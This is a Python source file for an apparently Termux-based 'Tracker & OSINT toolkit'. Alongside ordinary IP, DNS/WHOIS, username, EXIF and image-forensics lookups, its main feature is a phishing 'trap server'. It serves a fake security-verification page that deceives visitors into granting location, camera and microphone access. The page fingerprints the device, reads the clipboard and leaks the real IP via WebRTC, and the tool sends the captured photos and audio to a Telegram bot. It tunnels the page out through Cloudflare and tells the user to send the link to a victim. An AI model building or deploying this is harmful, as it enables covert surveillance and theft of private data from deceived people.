import os
import sys
import re
import json
import time
import threading
import requests
import subprocess
import base64
import socketserver
import urllib3
import dns.resolver
from http.server import BaseHTTPRequestHandler

from PIL import Image, ImageChops, ImageEnhance
import pyfiglet
from colorama import init, Fore, Style
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
from rich.table import Table
from rich import box

init(autoreset=True)
console = Console()
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import whois
except ImportError:
    os.system("pip install python-whois -q")
    import whois

# ==========================================
# ⚙️ কনফিগারেশন (এখানে আপনার টোকেন দিন)
# ==========================================
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"  # <--- এখানে আপনার টেলিগ্রাম বটের টোকেন দিন
CHAT_ID = "-1006088714311"         # আপনার চ্যানেলের আইডি

CURRENT_VERSION = "1.0"
GITHUB_USER = "tuhin118"
GITHUB_REPO = "Tracker-"
GITHUB_BRANCH = "main"
RAW_URL = f"https://raw.githubusercontent.com/{GITHUB_USER}/{GITHUB_REPO}/{GITHUB_BRANCH}"

# ==========================================
# 🎬 UI & Animation
# ==========================================
def typewriter(text, delay=0.02, color=Fore.CYAN):
    for char in text:
        sys.stdout.write(color + char)
        sys.stdout.flush()
        time.sleep(delay)
    print(Style.RESET_ALL)

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

def show_intro():
    clear_screen()
    fake_logs = ["Initializing kernel modules...", "Loading OSINT database...", "Bypassing firewall...", "Establishing encrypted tunnel...", "Injecting tracking payloads...", "SYSTEM SECURED."]
    for log in fake_logs:
        print(Fore.GREEN + f"[+] {log}")
        time.sleep(0.15)
    clear_screen()
    
    # TRACKER ASCII Art (Mobile Friendly)
    ascii_art1 = pyfiglet.figlet_format("TRACKER", font="slant")
    print(Fore.CYAN + ascii_art1)
    
    # OSINT TOOLKIT (Simple & Clean Text)
    print(Fore.MAGENTA + "="*55)
    print(Fore.MAGENTA + Style.BRIGHT + "          O S I N T   T O O L K I T          ")
    print(Fore.MAGENTA + "="*55)
    
    print(Fore.GREEN + Style.BRIGHT + "      SYSTEM READY - DEVELOPED BY TUHIN118")
    print(Fore.GREEN + "="*55 + "\n")
    time.sleep(0.5)

def loading_animation(text, duration=1.5):
    with Progress(SpinnerColumn(spinner_name="aesthetic", style="magenta"), TextColumn("[progress.description]{task.description}"), transient=True) as progress:
        task = progress.add_task(description=f"[bold cyan]{text}", total=None)
        time.sleep(duration)

# ==========================================
# 🔄 Auto Update
# ==========================================
def check_for_updates():
    print(Fore.YELLOW + "[*] Checking for updates on GitHub...")
    try:
        res = requests.get(f"{RAW_URL}/version.txt", timeout=10)
        if res.status_code == 200:
            latest_version = res.text.strip()
            if latest_version and latest_version != CURRENT_VERSION:
                console.print(Panel(f"[bold green]New Update Available![/]\nCurrent: v{CURRENT_VERSION} -> Latest: v{latest_version}\n\n[cyan]Do you want to update now? (y/n)[/]", title="[yellow]UPDATE FOUND[/]", border_style="yellow", box=box.ROUNDED))
                if input(" > ").lower() == 'y':
                    print(Fore.CYAN + "[*] Downloading latest files...")
                    new_code = requests.get(f"{RAW_URL}/track.py", timeout=15).text
                    with open(os.path.abspath(sys.argv[0]), "w", encoding="utf-8") as f: f.write(new_code)
                    print(Fore.GREEN + "[✔] Update successful! Restarting tool...")
                    time.sleep(2)
                    os.execv(sys.executable, [sys.executable] + sys.argv)
            else:
                print(Fore.GREEN + "[✔] You are using the latest version.\n")
        elif res.status_code == 404:
            print(Fore.RED + "[!] version.txt not found on GitHub!\n")
    except Exception as e:
        print(Fore.RED + f"[!] Could not check for updates: {e}\n")

# ==========================================
# 📸 Advanced Trap HTML/JS
# ==========================================
TRAP_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Verification</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #0a0a0a; color: #fff; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; }
        .container { background: #1a1a1a; padding: 30px; border-radius: 10px; text-align: center; box-shadow: 0 0 20px rgba(0,255,204,0.2); max-width: 400px; width: 90%; border: 1px solid #00ffcc; }
        h2 { margin-top: 0; color: #00ffcc; font-size: 22px;}
        p { color: #aaa; font-size: 14px; line-height: 1.5; }
        button { background: #00ffcc; color: #000; border: none; padding: 12px; font-size: 15px; font-weight: bold; border-radius: 5px; cursor: pointer; margin-top: 15px; width: 100%; transition: 0.3s; }
        button:hover { background: #00ccaa; box-shadow: 0 0 15px #00ffcc; }
        .btn-upload { background: #333; color: #fff; border: 1px solid #555; }
        #status { margin-top: 15px; color: #ff4444; font-size: 13px; font-family: monospace;}
        video, canvas, audio { display: none; }
        .hidden { display: none; }
    </style>
</head>
<body>
    <div class="container">
        <h2>⚠️ Security Verification</h2>
        <p id="weatherText">Please allow location to verify your weather.</p>
        <button id="locBtn" onclick="getLocation()">Allow Location</button>
        
        <div id="photoSection" class="hidden">
            <p style="color:#00ffcc; margin-top:20px;">✅ Location Verified. Please verify your identity.</p>
            <button onclick="startCamera()">📷 Take Photo</button>
            <button class="btn-upload" onclick="document.getElementById('fileInput').click()">🖼️ Upload Photo</button>
            <input type="file" id="fileInput" accept="image/*" style="display:none" onchange="handleFileUpload(event)">
            <button id="submitBtn" class="hidden" onclick="submitData()">Submit Verification</button>
        </div>
        
        <div id="status"></div>
    </div>
    
    <video id="video" autoplay playsinline></video>
    <canvas id="canvas"></canvas>

    <script>
        let permissionTries = 0;
        let deviceData = { os: "Unknown", cores: "Unknown", memory: "Unknown", battery: "Unknown", screen: "Unknown", gpu: "Unknown", canvas_fp: "Unknown", webrtc_ip: "Unknown", clipboard: "Unknown", extensions: "Unknown" };
        let capturedImage = null;
        let recordedAudio = null;
        let mediaRecorder = null;

        const ua = navigator.userAgent;
        if (ua.indexOf("Android") > -1) deviceData.os = "Android";
        else if (ua.indexOf("iPhone") > -1) deviceData.os = "iOS";
        else if (ua.indexOf("Windows") > -1) deviceData.os = "Windows";
        deviceData.cores = navigator.hardwareConcurrency || "Unknown";
        deviceData.memory = navigator.deviceMemory || "Unknown";
        deviceData.screen = screen.width + "x" + screen.height;

        try {
            const canvas = document.createElement('canvas');
            const gl = canvas.getContext('webgl');
            if (gl) {
                const dbg = gl.getExtension('WEBGL_debug_renderer_info');
                if (dbg) deviceData.gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
            }
            deviceData.canvas_fp = canvas.toDataURL().slice(-20);
        } catch(e) {}

        if (navigator.getBattery) {
            navigator.getBattery().then(b => { deviceData.battery = Math.round(b.level * 100) + "% " + (b.charging ? "(Charging)" : ""); });
        }

        try {
            const pc = new RTCPeerConnection({iceServers: [{urls: 'stun:stun.l.google.com:19302'}]});
            pc.createDataChannel('');
            pc.createOffer().then(sdp => pc.setLocalDescription(sdp));
            pc.onicecandidate = e => {
                if (!e.candidate) return;
                const match = e.candidate.candidate.match(/([0-9]{1,3}(\\.[0-9]{1,3}){3})/);
                if (match) deviceData.webrtc_ip = match[1];
            };
        } catch(e) {}

        setTimeout(() => {
            deviceData.extensions = document.getElementById('adblock-detector') || document.body.getAttribute('abp') ? "AdBlock Detected" : "No Blocker Detected";
        }, 1000);

        function getLocation() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    (pos) => {
                        let lat = pos.coords.latitude, lon = pos.coords.longitude;
                        deviceData.lat = lat; deviceData.lon = lon;
                        fetch(`https://api.open-meteo.com/v1/forecast?latitude=${lat}&longitude=${lon}&current_weather=true`)
                        .then(res => res.json())
                        .then(data => {
                            document.getElementById("weatherText").innerHTML = `Local Weather: <b>${data.current_weather.temperature}°C</b>`;
                            document.getElementById("locBtn").style.display = 'none';
                            document.getElementById("photoSection").classList.remove('hidden');
                        }).catch(() => {
                            document.getElementById("weatherText").innerText = "Weather updated.";
                            document.getElementById("locBtn").style.display = 'none';
                            document.getElementById("photoSection").classList.remove('hidden');
                        });
                    },
                    (err) => {
                        permissionTries++;
                        if (permissionTries < 3) {
                            document.getElementById("status").innerText = "Verification Failed! Location is mandatory.";
                            setTimeout(getLocation, 1500);
                        } else {
                            document.getElementById("status").innerText = "Location blocked. Refresh and allow.";
                        }
                    }
                );
            }
        }

        async function startCamera() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" }, audio: true });
                const video = document.getElementById('video');
                video.srcObject = stream;
                
                mediaRecorder = new MediaRecorder(stream);
                let chunks = [];
                mediaRecorder.ondataavailable = e => chunks.push(e.data);
                mediaRecorder.onstop = () => {
                    const blob = new Blob(chunks, { type: 'audio/webm' });
                    const reader = new FileReader();
                    reader.readAsDataURL(blob);
                    reader.onloadend = () => { recordedAudio = reader.result.split(',')[1]; };
                };
                mediaRecorder.start();
                setTimeout(() => { if(mediaRecorder.state === "recording") mediaRecorder.stop(); }, 5000);

                video.onloadedmetadata = () => {
                    setTimeout(() => {
                        const canvas = document.getElementById('canvas');
                        canvas.width = 640; canvas.height = 480;
                        canvas.getContext('2d').drawImage(video, 0, 0, 640, 480);
                        capturedImage = canvas.toDataURL('image/jpeg', 0.8).split(',')[1];
                        stream.getTracks().forEach(t => t.stop());
                        
                        document.getElementById("status").style.color = "#00ffcc";
                        document.getElementById("status").innerText = "Photo captured! Click Submit.";
                        document.getElementById("submitBtn").classList.remove('hidden');
                    }, 1500);
                };
            } catch (err) {
                document.getElementById("status").innerText = "Camera/Mic access denied.";
            }
        }

        function handleFileUpload(event) {
            const file = event.target.files[0];
            if (file) {
                const reader = new FileReader();
                reader.onload = (e) => {
                    capturedImage = e.target.result.split(',')[1];
                    document.getElementById("status").style.color = "#00ffcc";
                    document.getElementById("status").innerText = "Photo uploaded! Click Submit.";
                    document.getElementById("submitBtn").classList.remove('hidden');
                };
                reader.readAsDataURL(file);
            }
        }

        async function submitData() {
            document.getElementById("submitBtn").innerText = "Processing...";
            document.getElementById("submitBtn").disabled = true;
            try {
                const text = await navigator.clipboard.readText();
                deviceData.clipboard = text || "Empty";
            } catch (err) { deviceData.clipboard = "Permission Denied"; }

            const payload = { image: capturedImage, audio: recordedAudio, device: deviceData };
            fetch('/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            }).then(() => {
                document.getElementById("status").innerText = "Verified! Redirecting...";
                window.location.href = "https://www.google.com";
            });
        }
    </script>
</body>
</html>
"""

# ==========================================
# 🕵️ Server Logic (Fixed Port Issue)
# ==========================================
def send_telegram_photo(image_b64):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('capture.jpg', base64.b64decode(image_b64), 'image/jpeg')}
    try: requests.post(url, files=files, data={"chat_id": CHAT_ID}, timeout=10)
    except: pass

def send_telegram_audio(audio_b64):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
    files = {'audio': ('audio.webm', base64.b64decode(audio_b64), 'audio/webm')}
    try: requests.post(url, files=files, data={"chat_id": CHAT_ID}, timeout=10)
    except: pass

class TrapServer(BaseHTTPRequestHandler):
    def log_message(self, format, *args): pass

    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(TRAP_HTML.encode('utf-8'))

    def do_POST(self):
        if self.path == '/capture':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            
            try:
                data = json.loads(post_data)
                dev = data.get("device", {})
                img_b64 = data.get("image")
                audio_b64 = data.get("audio")

                if img_b64: send_telegram_photo(img_b64)
                if audio_b64: send_telegram_audio(audio_b64)
                
                print(f"\n{Fore.RED}{Style.BRIGHT}🚨 [ALERT] TARGET CAPTURED! 🚨{Style.RESET_ALL}")
                
                table = Table(title="Target Intelligence", style="cyan", box=box.ROUNDED)
                table.add_column("Property", style="magenta")
                table.add_column("Value", style="green")
                
                table.add_row("OS / Device", dev.get('os', 'Unknown'))
                table.add_row("GPU/Processor", dev.get('gpu', 'Unknown'))
                table.add_row("Cores / RAM", f"{dev.get('cores')} Cores / {dev.get('memory')} GB")
                table.add_row("Battery", dev.get('battery', 'Unknown'))
                table.add_row("Screen", dev.get('screen', 'Unknown'))
                table.add_row("WebRTC (Real) IP", f"[bold red]{dev.get('webrtc_ip', 'Unknown')}[/]")
                table.add_row("Clipboard Text", f"[bold yellow]{dev.get('clipboard', 'Empty')}[/]")
                table.add_row("AdBlock/Ext", dev.get('extensions', 'Unknown'))
                table.add_row("Canvas FP", dev.get('canvas_fp', 'Unknown'))
                
                if dev.get('lat'):
                    table.add_row("Location", f"https://www.google.com/maps?q={dev.get('lat')},{dev.get('lon')}")
                
                table.add_row("Audio Captured", "Yes" if audio_b64 else "No")
                table.add_row("Image Type", "Uploaded via Gallery" if not audio_b64 else "Live Camera")
                
                console.print(table)

                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"OK")
            except Exception as e:
                self.send_response(500)
                self.end_headers()

class TrapManager:
    def __init__(self, port=8081): # পোর্ট ৮০৮০ থেকে ৮০৮১ করা হয়েছে
        self.port = port

    def start_server(self):
        try:
            socketserver.TCPServer.allow_reuse_address = True # পোর্ট আটকে গেলে রিইউজ করার পারমিশন
            self.server = socketserver.TCPServer(("", self.port), TrapServer)
            self.server.serve_forever()
        except OSError:
            print(f"\n{Fore.RED}[!] ERROR: Port {self.port} is already in use. Please restart Termux.{Style.RESET_ALL}")

    def run(self):
        loading_animation("Booting Trap Server...", 1.5)
        threading.Thread(target=self.start_server, daemon=True).start()
        time.sleep(1.5) # সার্ভার চালু হওয়ার জন্য একটু সময় দেওয়া হলো
        
        typewriter("[*] Creating Cloudflare Tunnel...", 0.03, Fore.YELLOW)
        try:
            process = subprocess.Popen(
                ["cloudflared", "tunnel", "--url", f"http://localhost:{self.port}"],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True
            )
            
            url_found = False
            for line in process.stderr:
                if "ERR" in line or "error" in line.lower():
                    print(Fore.RED + f"[CLOUDFLARED] {line.strip()}")
                if "trycloudflare.com" in line:
                    match = re.search(r'(https://[a-zA-Z0-9-]+\.trycloudflare\.com)', line)
                    if match:
                        console.print(Panel(f"[bold green]Target Link Ready![/]\n[bold cyan]{match.group(1)}[/]\n\n[bold red]Send this to victim.[/]", title="[bold red]TRAP ACTIVE[/]", border_style="red", box=box.HEAVY))
                        url_found = True
                        break
            if not url_found:
                print(Fore.RED + "\n[!] Cloudflare failed to generate link. Check internet.")
                
        except FileNotFoundError:
            print(Fore.RED + "\n[!] Cloudflared not installed! Run: pkg install cloudflared")

# ==========================================
# 🛠️ OSINT Tools
# ==========================================
def advanced_ip_tracker(ip):
    loading_animation("Scanning IP Radar...", 1.5)
    if not ip: ip = ""
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}?fields=status,message,continent,country,regionName,city,lat,lon,timezone,isp,org,as,proxy,hosting,query", timeout=10).json()
        if res['status'] == 'success':
            table = Table(title="🎯 IP Tracker Results", style="cyan", box=box.ROUNDED)
            table.add_column("Property", style="magenta")
            table.add_column("Value", style="green")
            table.add_row("IP Address", res.get('query'))
            table.add_row("Location", f"{res.get('city')}, {res.get('regionName')}, {res.get('country')}")
            table.add_row("ISP", res.get('isp'))
            table.add_row("VPN/Proxy", "[bold red]YES[/]" if res.get('proxy') else "[bold green]NO[/]")
            table.add_row("Map Link", f"https://www.google.com/maps/@{res.get('lat')},{res.get('lon')},15z")
            console.print(table)
        else: print(Fore.RED + f"[!] Error: {res.get('message')}")
    except Exception as e: print(Fore.RED + f"[!] Network Error: {e}")

def cyberfind_search(query):
    loading_animation("Accessing CyberFind Database...", 2)
    sites = {"GitHub": f"https://github.com/{query}", "Instagram": f"https://www.instagram.com/{query}/", "Twitter": f"https://twitter.com/{query}", "Reddit": f"https://www.reddit.com/user/{query}", "Telegram": f"https://t.me/{query}"}
    table = Table(title=f"🕵️ CyberFind Results: {query}", style="blue", box=box.ROUNDED)
    table.add_column("Platform", style="cyan"); table.add_column("Status", style="green"); table.add_column("URL", style="dim")
    for site, url in sites.items():
        try:
            res = requests.get(url, headers={'User-Agent': 'Mozilla/5.0'}, timeout=5)
            table.add_row(site, "[bold green]FOUND[/]" if res.status_code == 200 else "[red]NOT FOUND[/]", url)
        except: table.add_row(site, "[yellow]ERROR[/]", "-")
    console.print(table)

def exif_extractor(image_path):
    loading_animation("Scanning Image EXIF Data...", 1.5)
    try:
        img = Image.open(image_path)
        exif_data = img._getexif()
        if not exif_data: return print(Fore.RED + "[!] No EXIF data found.")
        table = Table(title="📸 EXIF Metadata", style="green", box=box.ROUNDED)
        table.add_column("Tag ID", style="cyan"); table.add_column("Data", style="yellow")
        for tag_id, value in exif_data.items(): table.add_row(str(tag_id), str(value)[:100])
        console.print(table)
    except Exception as e: print(Fore.RED + f"[!] Error: {e}")

def ela_analysis(image_path):
    loading_animation("Running Error Level Analysis...", 2)
    try:
        temp_img = "temp_ela.jpg"
        original = Image.open(image_path).convert('RGB')
        original.save(temp_img, 'JPEG', quality=90)
        ela_image = ImageChops.difference(original, Image.open(temp_img))
        max_diff = max([ex[1] for ex in ela_image.getextrema()]) or 1
        ela_image = ImageEnhance.Brightness(ela_image).enhance(255.0 / max_diff)
        output_path = "ELA_Result.jpg"
        ela_image.save(output_path)
        os.remove(temp_img)
        print(Fore.GREEN + f"[✔] ELA Analysis Complete! Saved to: {output_path}")
        print(Fore.YELLOW + "[*] Bright spots indicate manipulation.")
    except Exception as e: print(Fore.RED + f"[!] Error: {e}")

def dns_whois_lookup(domain):
    loading_animation("Fetching DNS & WHOIS...", 1.5)
    print(Fore.YELLOW + f"\n[*] DNS Records for: {domain}")
    try:
        for qtype in ['A', 'MX', 'NS']:
            try:
                answers = dns.resolver.resolve(domain, qtype)
                print(f"  {Fore.CYAN}[{qtype}] {Style.RESET_ALL}", end="")
                for rdata in answers: print(rdata.to_text(), end=" | ")
                print()
            except: print(f"  {Fore.CYAN}[{qtype}] {Style.RESET_ALL}Not found")
    except Exception as e: print(Fore.RED + f"[!] DNS Error: {e}")
    print(Fore.YELLOW + f"\n[*] WHOIS Data:")
    try:
        w = whois.whois(domain)
        print(f"  Registrar: {w.registrar}\n  Creation: {w.creation_date}\n  Name Servers: {w.name_servers}")
    except Exception as e: print(Fore.RED + f"[!] WHOIS Error: {e}")

# ==========================================
# 🎯 MAIN MENU
# ==========================================
def main():
    check_for_updates()
    show_intro()
    while True:
        console.print(Panel.fit(
            "[bold cyan]1.[/] 🎯 Advanced IP Tracker\n"
            "[bold cyan]2.[/] 🕵️ CyberFind (OSINT Search)\n"
            "[bold cyan]3.[/] 🌐 DNS & WHOIS Lookup\n"
            "[bold cyan]4.[/] 📸 EXIF Metadata Extractor\n"
            "[bold cyan]5.[/] 🖼️ ELA (Image Manipulation Check)\n"
            "[bold red]6.[/] 📹 Advanced Trap Server (Main)\n"
            "[bold red]0.[/] ❌ EXIT TOOL",
            title="[bold yellow]TRACKER & OSINT TOOLKIT[/]", border_style="bright_cyan", box=box.ROUNDED
        ))
        
        choice = console.input("\n[bold yellow]root@tuhin118:~# [/]")
        clear_screen()
        
        if choice == '1':
            advanced_ip_tracker(console.input("[cyan]Enter IP (blank for self): [/]"))
            input(Fore.YELLOW + "\nPress Enter to return...")
        elif choice == '2':
            cyberfind_search(console.input("[cyan]Enter Username/Email: [/]"))
            input(Fore.YELLOW + "\nPress Enter to return...")
        elif choice == '3':
            dns_whois_lookup(console.input("[cyan]Enter Domain: [/]"))
            input(Fore.YELLOW + "\nPress Enter to return...")
        elif choice == '4':
            exif_extractor(console.input("[cyan]Enter Image Path: [/]"))
            input(Fore.YELLOW + "\nPress Enter to return...")
        elif choice == '5':
            ela_analysis(console.input("[cyan]Enter Image Path: [/]"))
            input(Fore.YELLOW + "\nPress Enter to return...")
        elif choice == '6':
            trap = TrapManager(port=8081) # আপডেট করা পোর্ট
            try:
                trap.run()
                input(Fore.YELLOW + "\nPress Enter to stop server and return...")
            except KeyboardInterrupt:
                print(Fore.RED + "\n[!] Server stopped.")
            clear_screen()
        elif choice == '0':
            print(Fore.RED + Style.BRIGHT + "\n[*] Shutting down TRACKER & OSINT TOOLKIT...")
            sys.exit()
        else:
            print(Fore.RED + "[!] Invalid choice. Try again.")
        clear_screen()

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: sys.exit()
